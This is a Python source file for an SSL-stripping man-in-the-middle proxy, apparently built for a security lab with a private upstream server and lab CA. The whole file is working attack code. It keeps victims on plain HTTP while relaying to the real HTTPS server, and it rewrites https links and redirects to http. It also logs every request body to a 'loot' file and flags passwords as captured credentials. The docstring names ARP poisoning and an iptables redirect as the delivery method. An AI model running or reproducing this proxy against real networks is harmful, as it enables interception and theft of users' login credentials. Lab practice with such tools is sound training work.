"""SSL stripping proxy (runs on the attacker).

Two-faced middleman: it speaks plain HTTP to the victim but real HTTPS to the
server. By keeping the victim on plaintext it never upgrades to HTTPS, so
everything it sends (including the login password) is readable here and saved
to the loot file.

Traffic reaches this proxy via ARP poisoning (tools/arp_poisoning) plus an
iptables rule that redirects the victim's port-80 traffic to port 8080. See
README.md for the full run procedure.
"""

from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from datetime import datetime
from pathlib import Path
import http.client
import json
import ssl

LISTEN_ADDR = ("0.0.0.0", 8080)       # the iptables rule redirects victim :80 here
UPSTREAM_HOST = "10.10.11.6"          # the real HTTPS server
UPSTREAM_PORT = 443
LAB_CA = "/lab-ca/root.crt"
LOOT_FILE = Path("/data/loot/ssl_strip_loot.jsonl")

# Headers that describe one hop only and must not be blindly relayed.
HOP_BY_HOP = {
    "connection", "keep-alive", "transfer-encoding", "te", "trailer",
    "upgrade", "proxy-authorization", "proxy-authenticate", "content-length",
}


def upstream_context():
    """Attacker's own HTTPS trust rules - it verifies the real server normally."""
    try:
        return ssl.create_default_context(cafile=LAB_CA)
    except FileNotFoundError:
        return ssl.create_default_context()


def save_loot(src_ip, method, path, body):
    """Record one intercepted request; shout if it carries credentials."""
    text = body.decode(errors="replace") if body else ""
    entry = {
        "time": datetime.now().isoformat(timespec="seconds"),
        "victim": src_ip,
        "request": f"{method} {path}",
        "body": text,
    }
    LOOT_FILE.parent.mkdir(parents=True, exist_ok=True)
    with LOOT_FILE.open("a", encoding="utf-8") as f:
        f.write(json.dumps(entry) + "\n")

    flag = "  <== CREDENTIALS" if "password" in text.lower() else ""
    print(f"[LOOT] {src_ip}  {method} {path}  {text}{flag}", flush=True)


def fetch_over_https(method, path, headers, body):
    """Fetch the real page from the server over HTTPS (the secure half)."""
    conn = http.client.HTTPSConnection(
        UPSTREAM_HOST, UPSTREAM_PORT, timeout=5, context=upstream_context()
    )
    forward = {k: v for k, v in headers.items() if k.lower() not in HOP_BY_HOP}
    forward["Host"] = UPSTREAM_HOST
    forward["Accept-Encoding"] = "identity"     # avoid compression so we can rewrite text
    conn.request(method, path, body=body, headers=forward)

    response = conn.getresponse()
    data = response.read()
    out_headers = []
    for key, value in response.getheaders():
        if key.lower() in HOP_BY_HOP:
            continue
        if key.lower() == "location":           # keep any redirect on http too
            value = value.replace("https://", "http://")
        out_headers.append((key, value))
    conn.close()
    return response.status, out_headers, data


class StripHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        self.relay()

    def do_POST(self):
        self.relay()

    def relay(self):
        length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(length) if length else None

        save_loot(self.client_address[0], self.command, self.path, body)

        try:
            status, headers, data = fetch_over_https(
                self.command, self.path, self.headers, body
            )
        except Exception as error:
            self.send_error(502, f"upstream error: {error}")
            return

        data = data.replace(b"https://", b"http://")   # strip SSL from any links in the page

        self.send_response(status)
        for key, value in headers:
            self.send_header(key, value)
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        if data:
            self.wfile.write(data)

    def log_message(self, *args):
        pass        # silence default logging; we already print everything we want


def main():
    server = ThreadingHTTPServer(LISTEN_ADDR, StripHandler)
    print(f"SSL stripping proxy on {LISTEN_ADDR[0]}:{LISTEN_ADDR[1]} "
          f"-> https://{UPSTREAM_HOST}:{UPSTREAM_PORT}", flush=True)
    print(f"Loot: {LOOT_FILE}", flush=True)
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\nProxy stopped.")
    finally:
        server.server_close()


if __name__ == "__main__":
    main()
